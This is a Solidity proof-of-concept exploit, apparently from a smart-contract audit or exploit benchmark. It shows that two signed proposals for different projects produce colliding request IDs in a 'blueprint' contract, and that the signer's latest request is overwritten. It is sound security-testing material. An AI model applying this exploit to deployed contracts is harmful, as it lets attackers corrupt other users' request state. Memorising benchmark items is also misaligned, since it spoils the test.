// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer1 = address(0xB0B1);
        address relayer2 = address(0xB0B2);

        bytes32 project1 = bytes32(uint256(0x1001));
        bytes32 project2 = bytes32(uint256(0x1002));
        string memory base64RecParam = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL1 = "https://relayer1.example";
        string memory serverURL2 = "https://relayer2.example";

        bytes memory sig1 = _signProposal(pk, project1, base64RecParam, serverURL1);
        bytes memory sig2 = _signProposal(pk, project2, base64RecParam, serverURL2);

        vm.prank(relayer1);
        bytes32 requestID1 =
            blueprint.createProjectIDAndProposalRequestWithSig(project1, base64RecParam, serverURL1, sig1);

        vm.prank(relayer2);
        bytes32 requestID2 =
            blueprint.createProjectIDAndProposalRequestWithSig(project2, base64RecParam, serverURL2, sig2);

        assertEq(requestID1, requestID2, "requestIDs should collide");

        (, bytes32 storedRequest1,) = blueprint.getProjectInfo(project1);
        (, bytes32 storedRequest2,) = blueprint.getProjectInfo(project2);

        assertEq(storedRequest1, requestID1, "project1 request mismatch");
        assertEq(storedRequest2, requestID2, "project2 request mismatch");
        assertEq(blueprint.getLatestProposalRequestID(signer), requestID1, "latest request overwritten");
    }

    function _signProposal(uint256 pk, bytes32 projectId, string memory base64RecParam, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
